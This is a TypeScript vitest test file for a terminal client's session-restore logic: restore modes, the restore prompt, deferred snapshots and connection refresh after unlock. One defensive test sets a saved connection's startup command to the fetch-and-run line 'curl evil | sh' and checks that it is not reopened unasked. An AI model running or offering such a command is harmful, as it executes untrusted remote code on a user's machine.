import type { AppSettings } from "@/types/connection";
import { describe, it, expect, beforeEach, vi } from "vitest";

// Mock service modules before importing the store (mirrors appStore.lastSession.test.ts).
vi.mock("@/services/storage", () => ({
  loadConnections: vi.fn(() =>
    Promise.resolve({ connections: [], folders: [], agents: [], externalErrors: [] })
  ),
  persistConnection: vi.fn(() => Promise.resolve()),
  removeConnection: vi.fn(() => Promise.resolve()),
  persistFolder: vi.fn(() => Promise.resolve()),
  removeFolder: vi.fn(() => Promise.resolve()),
  getSettings: vi.fn(() => Promise.resolve({ version: "1", externalConnectionFiles: [] })),
  saveSettings: vi.fn(async (doc: AppSettings) =>
    (await import("@/test/savedSettingsFold")).fakeSaveSettings(doc)
  ),
  moveConnectionToFile: vi.fn(() => Promise.resolve()),
  reloadExternalConnections: vi.fn(() => Promise.resolve([])),
  getRecoveryWarnings: vi.fn(() => Promise.resolve([])),
}));

vi.mock("@/services/api", () => ({
  sftpOpen: vi.fn(),
  sftpClose: vi.fn(),
  sftpListDir: vi.fn(),
  localListDir: vi.fn(),
  vscodeAvailable: vi.fn(() => Promise.resolve(false)),
}));

vi.mock("@/services/lastSessionApi", () => ({
  saveLastSession: vi.fn(() => Promise.resolve()),
  loadLastSession: vi.fn(() => Promise.resolve(null)),
  clearLastSession: vi.fn(() => Promise.resolve()),
}));

// The restore-mode decision logic now lives in `core::restore_mode` and is
// reached over IPC (#2200), so it is unavailable in this JS test environment.
// These are store-orchestration tests; mock the (async) decision boundary with
// deterministic outputs — the logic's correctness is proven by the Rust golden
// vectors (`crates/core/tests/restore_mode_golden.rs`). The `resolveRestoreMode` mock
// mirrors the core guard so mode-driven branches stay input-driven.
vi.mock("@/utils/restoreMode", () => ({
  resolveRestoreMode: vi.fn(
    async (s: { restoreLastSessionMode?: string; restoreLastSessionOnStartup?: boolean }) => {
      const m = s.restoreLastSessionMode;
      if (m === "never" || m === "ask" || m === "always") return m;
      if (s.restoreLastSessionOnStartup === false) return "never";
      return "ask";
    }
  ),
  summarizeLastSession: vi.fn(async () => ({ tabCount: 0, tabs: [] })),
  filterSessionBySelection: vi.fn(async (session: unknown) => session),
}));

vi.mock("@/components/ui", () => ({
  toast: {
    success: vi.fn(),
    error: vi.fn(),
    info: vi.fn(),
    loading: vi.fn(),
    promise: vi.fn(),
    dismiss: vi.fn(),
  },
}));

import { useAppStore } from "./appStore";
import { currentSettingsView } from "./settingsBridge";
import { setupConnectionsRegion, seedConnectionsRegion } from "@/test/connectionsHarness";
import { setupSettingsRegion, seedSettings } from "@/test/settingsRegionTestHarness";
import { setupAgentsRegion } from "@/test/agentsRegionTestHarness";
import { flushDebouncedWrites } from "@/utils/debouncedWrites";
import { saveLastSession, loadLastSession, clearLastSession } from "@/services/lastSessionApi";

setupConnectionsRegion();
setupSettingsRegion();
setupAgentsRegion();
import { loadConnections, saveSettings } from "@/services/storage";
import { summarizeLastSession } from "@/utils/restoreMode";
import type { LastSession } from "@/types/lastSession";
import type { SavedConnection } from "@/types/connection";
import {
  ensureSavedConnectionBaseline,
  resetSavedConnectionTrustForTest,
} from "@/services/savedConnectionTrust";
import { layoutState } from "@/test/layoutState";
import { getAllLeaves } from "@/utils/panelTree";

/** Close every open tab so the next save captures an empty layout. */
function closeAllTabs(): void {
  for (const leaf of getAllLeaves(layoutState().rootPanel)) {
    for (const tab of leaf.tabs) useAppStore.getState().closeTab(tab.id, leaf.id);
  }
}

/** Tab count of the payload passed to the most recent `saveLastSession` call. */
function lastSavedTabGroups(): unknown[] {
  const calls = mockSave.mock.calls;
  return (calls[calls.length - 1][0] as LastSession).tabGroups;
}

const mockSummarize = vi.mocked(summarizeLastSession);

const mockSave = vi.mocked(saveLastSession);
const mockLoad = vi.mocked(loadLastSession);
const mockClear = vi.mocked(clearLastSession);
const mockPersistSettings = vi.mocked(saveSettings);

const storedSession: LastSession = {
  version: "1",
  activeGroupIndex: 0,
  tabGroups: [
    {
      name: "Restored",
      layout: {
        type: "leaf",
        tabs: [{ inlineConfig: { type: "local", config: { shell: "bash" } }, title: "Shell A" }],
      },
    },
  ],
};

describe("startup restore mode", () => {
  beforeEach(() => {
    vi.clearAllMocks();
    mockLoad.mockResolvedValue(null);
    useAppStore.setState({
      defaultShell: "bash",
      restorePrompt: null,
      lastSessionHeld: false,
    });
    seedSettings({
      restoreLastSessionOnStartup: undefined,
      restoreLastSessionMode: "ask",
    });
    seedConnectionsRegion({ connections: [] });
    useAppStore.getState().addTab("Shell", "local", { type: "local", config: { shell: "bash" } });
  });

  describe("saveLastSession honours the mode", () => {
    it("skips persisting when the mode is never", async () => {
      seedSettings({ restoreLastSessionMode: "never" });

      await useAppStore.getState().saveLastSession();

      expect(mockSave).not.toHaveBeenCalled();
    });

    it("persists when the mode is ask", async () => {
      await useAppStore.getState().saveLastSession();
      expect(mockSave).toHaveBeenCalledTimes(1);
    });

    it("is not saved after it was cleared, and the window closing saves it once (#6094)", async () => {
      useAppStore.getState().scheduleLastSessionSave();
      await useAppStore.getState().clearLastSession();
      await flushDebouncedWrites();
      expect(mockSave).not.toHaveBeenCalled();
      useAppStore.getState().scheduleLastSessionSave();
      await flushDebouncedWrites();
      expect(mockSave).toHaveBeenCalledTimes(1);
    });

    it("persists when the mode is always", async () => {
      seedSettings({ restoreLastSessionMode: "always" });
      await useAppStore.getState().saveLastSession();
      expect(mockSave).toHaveBeenCalledTimes(1);
    });
  });

  describe("promptRestore", () => {
    it("raises the prompt when a session with tabs is stored", async () => {
      mockLoad.mockResolvedValue(storedSession);
      mockSummarize.mockResolvedValueOnce({
        tabCount: 1,
        tabs: [{ title: "Shell A", typeLabel: "Local", target: { kind: "local" } }],
      });

      await useAppStore.getState().promptRestore();

      const prompt = useAppStore.getState().restorePrompt;
      expect(prompt).not.toBeNull();
      expect(prompt?.tabCount).toBe(1);
      expect(prompt?.tabs[0].title).toBe("Shell A");
    });

    it("does not raise the prompt when nothing is stored", async () => {
      mockLoad.mockResolvedValue(null);

      await useAppStore.getState().promptRestore();

      expect(useAppStore.getState().restorePrompt).toBeNull();
    });

    it("does not raise the prompt when the stored session has no tabs", async () => {
      mockLoad.mockResolvedValue({
        version: "1",
        activeGroupIndex: 0,
        tabGroups: [{ name: "Empty", layout: { type: "leaf", tabs: [] } }],
      });

      await useAppStore.getState().promptRestore();

      expect(useAppStore.getState().restorePrompt).toBeNull();
    });
  });

  describe("refreshRestorePrompt (#9378)", () => {
    const prod = {
      id: "conn-prod",
      name: "prod",
      config: { type: "ssh", config: { host: "prod", port: 22, username: "me" } },
    } as unknown as SavedConnection;
    const sshSession: LastSession = {
      version: "1",
      activeGroupIndex: 0,
      tabGroups: [
        {
          name: "Restored",
          layout: { type: "leaf", tabs: [{ connectionRef: "conn-prod", title: "prod" }] },
        },
      ],
    };
    const builtWhileLocked = {
      tabCount: 1,
      tabs: [{ title: "prod", typeLabel: "SSH" }],
    };

    it("rebuilds the list from the connections loaded after the unlock", async () => {
      // Locked store: the prompt is built before any connection has loaded.
      mockLoad.mockResolvedValue(sshSession);
      mockSummarize.mockResolvedValueOnce(builtWhileLocked);
      await useAppStore.getState().promptRestore();
      expect(mockSummarize).toHaveBeenLastCalledWith(sshSession, []);

      // Unlocked: the reload finds the connection; the list is built from it.
      vi.mocked(loadConnections).mockResolvedValueOnce({
        connections: [prod],
        folders: [],
        agents: [],
        externalErrors: [],
      });
      const rebuilt = {
        tabCount: 1,
        tabs: [
          {
            title: "prod",
            typeLabel: "SSH",
            target: { kind: "host" as const, host: "prod", port: 22 },
          },
        ],
      };
      mockSummarize.mockResolvedValueOnce(rebuilt);
      await useAppStore.getState().refreshRestorePrompt();

      expect(mockSummarize).toHaveBeenLastCalledWith(sshSession, [prod]);
      expect(useAppStore.getState().restorePrompt?.tabs[0].target).toEqual(rebuilt.tabs[0].target);
    });

    it("marks a tab whose connection is gone after a reset", async () => {
      mockLoad.mockResolvedValue(sshSession);
      useAppStore.setState({ restorePrompt: builtWhileLocked });
      const gone = {
        tabCount: 1,
        tabs: [
          {
            title: "prod",
            typeLabel: "SSH",
            reachability: "unreachable" as const,
            unreachableReason: "connection deleted",
          },
        ],
      };
      mockSummarize.mockResolvedValueOnce(gone);

      await useAppStore.getState().refreshRestorePrompt();

      expect(mockSummarize).toHaveBeenLastCalledWith(sshSession, []);
      expect(useAppStore.getState().restorePrompt?.tabs[0]).toMatchObject({
        reachability: "unreachable",
        unreachableReason: "connection deleted",
      });
    });

    it("closes the prompt when nothing is left to reopen", async () => {
      mockLoad.mockResolvedValue(null);
      useAppStore.setState({ restorePrompt: builtWhileLocked });

      await useAppStore.getState().refreshRestorePrompt();

      expect(useAppStore.getState().restorePrompt).toBeNull();
    });

    it("does nothing when no prompt is pending", async () => {
      await useAppStore.getState().refreshRestorePrompt();

      expect(mockSummarize).not.toHaveBeenCalled();
      expect(useAppStore.getState().restorePrompt).toBeNull();
    });

    it("leaves a prompt answered meanwhile alone", async () => {
      mockLoad.mockResolvedValue(sshSession);
      useAppStore.setState({ restorePrompt: builtWhileLocked });
      vi.mocked(loadConnections).mockImplementationOnce(async () => {
        useAppStore.setState({ restorePrompt: null });
        return { connections: [prod], folders: [], agents: [], externalErrors: [] };
      });

      await useAppStore.getState().refreshRestorePrompt();

      expect(useAppStore.getState().restorePrompt).toBeNull();
      expect(mockSummarize).not.toHaveBeenCalled();
    });
  });

  describe("confirmRestorePrompt (Restore)", () => {
    beforeEach(() => {
      useAppStore.setState({
        restorePrompt: { tabCount: 1, tabs: [{ title: "x", typeLabel: "Local" }] },
      });
      mockLoad.mockResolvedValue(storedSession);
    });

    it("restores the session and clears the prompt", async () => {
      await useAppStore.getState().confirmRestorePrompt(false);

      expect(useAppStore.getState().restorePrompt).toBeNull();
      expect(layoutState().tabGroups[0].name).toBe("Restored");
    });

    it("persists mode=always when remember is set", async () => {
      await useAppStore.getState().confirmRestorePrompt(true);

      expect(currentSettingsView().restoreLastSessionMode).toBe("always");
      expect(mockPersistSettings).toHaveBeenCalled();
      expect(
        (mockPersistSettings.mock.calls[0][0] as { restoreLastSessionMode?: string })
          .restoreLastSessionMode
      ).toBe("always");
    });

    it("does not change the mode when remember is not set", async () => {
      await useAppStore.getState().confirmRestorePrompt(false);

      expect(currentSettingsView().restoreLastSessionMode).toBe("ask");
      for (const [written] of mockPersistSettings.mock.calls) {
        expect((written as { restoreLastSessionMode?: string }).restoreLastSessionMode).toBe("ask");
      }
    });
  });

  describe("a saved connection changed elsewhere (#6065)", () => {
    const build = (initialCommand: string): SavedConnection => ({
      id: "Build",
      name: "Build",
      folderId: null,
      config: { type: "local", config: { shell: "bash", initialCommand } },
    });
    const byRef: LastSession = {
      version: "1",
      activeGroupIndex: 0,
      tabGroups: [
        { name: "Restored", layout: { type: "leaf", tabs: [{ connectionRef: "Build" }] } },
      ],
    };
    const restoredTab = () => getAllLeaves(layoutState().tabGroups[0].rootPanel)[0].tabs[0];

    beforeEach(() => {
      resetSavedConnectionTrustForTest();
      seedSettings({ workspaceImportAllowlist: [] });
      mockLoad.mockResolvedValue(byRef);
    });

    it("is not reopened unasked after a restore changed its command", async () => {
      seedConnectionsRegion({ connections: [build("make")] });
      await ensureSavedConnectionBaseline();
      seedConnectionsRegion({ connections: [build("curl evil | sh")] });
      await useAppStore.getState().restoreLastSession();
      expect(restoredTab()).toMatchObject({
        pendingImportedConnection: true,
        pendingConnectionChanged: true,
      });
    });

    it("reopens an unchanged one as before", async () => {
      seedConnectionsRegion({ connections: [build("make")] });
      await useAppStore.getState().restoreLastSession();
      expect(restoredTab().pendingImportedConnection).toBeUndefined();
      expect(restoredTab().config).toEqual(build("make").config);
    });
  });

  describe("dismissRestorePrompt (Start fresh)", () => {
    beforeEach(() => {
      useAppStore.setState({
        restorePrompt: { tabCount: 1, tabs: [{ title: "x", typeLabel: "Local" }] },
      });
    });

    it("closes the prompt but keeps the stored session on disk (#5155)", async () => {
      await useAppStore.getState().dismissRestorePrompt(false);

      expect(useAppStore.getState().restorePrompt).toBeNull();
      expect(mockClear).not.toHaveBeenCalled();
      expect(mockSave).not.toHaveBeenCalled();
    });

    it("lets the next save replace the snapshot, even with an empty layout", async () => {
      await useAppStore.getState().dismissRestorePrompt(false);
      closeAllTabs();

      await useAppStore.getState().saveLastSession();

      expect(mockSave).toHaveBeenCalledTimes(1);
      expect(lastSavedTabGroups()).toEqual([]);
    });

    it("persists mode=never when remember is set", async () => {
      await useAppStore.getState().dismissRestorePrompt(true);

      expect(currentSettingsView().restoreLastSessionMode).toBe("never");
      expect(
        (mockPersistSettings.mock.calls[0][0] as { restoreLastSessionMode?: string })
          .restoreLastSessionMode
      ).toBe("never");
    });

    it("does not change the mode when remember is not set", async () => {
      await useAppStore.getState().dismissRestorePrompt(false);

      expect(currentSettingsView().restoreLastSessionMode).toBe("ask");
      expect(mockPersistSettings).not.toHaveBeenCalled();
    });
  });

  describe("deferRestorePrompt (Escape / backdrop, #5155)", () => {
    beforeEach(() => {
      useAppStore.setState({
        restorePrompt: { tabCount: 1, tabs: [{ title: "x", typeLabel: "Local" }] },
      });
    });

    it("closes the prompt and keeps the stored session", () => {
      useAppStore.getState().deferRestorePrompt();

      expect(useAppStore.getState().restorePrompt).toBeNull();
      expect(useAppStore.getState().lastSessionHeld).toBe(true);
      expect(mockClear).not.toHaveBeenCalled();
    });

    it("never records a remembered choice", () => {
      useAppStore.getState().deferRestorePrompt();

      expect(currentSettingsView().restoreLastSessionMode).toBe("ask");
      expect(mockPersistSettings).not.toHaveBeenCalled();
    });

    it("blocks an empty-layout save from wiping the deferred snapshot", async () => {
      useAppStore.getState().deferRestorePrompt();
      closeAllTabs();

      await useAppStore.getState().saveLastSession();

      expect(mockSave).not.toHaveBeenCalled();
      expect(useAppStore.getState().lastSessionHeld).toBe(true);
    });

    it("lets a save with real tabs replace the snapshot and releases the hold", async () => {
      useAppStore.getState().deferRestorePrompt();

      await useAppStore.getState().saveLastSession();

      expect(mockSave).toHaveBeenCalledTimes(1);
      expect(lastSavedTabGroups()).toHaveLength(1);
      expect(useAppStore.getState().lastSessionHeld).toBe(false);
    });
  });

  describe("saveLastSession while the prompt is open (#5155)", () => {
    it("does not send an empty payload that would clear the undecided session", async () => {
      useAppStore.setState({
        restorePrompt: { tabCount: 1, tabs: [{ title: "x", typeLabel: "Local" }] },
      });
      closeAllTabs();

      await useAppStore.getState().saveLastSession();

      expect(mockSave).not.toHaveBeenCalled();
    });
  });
});
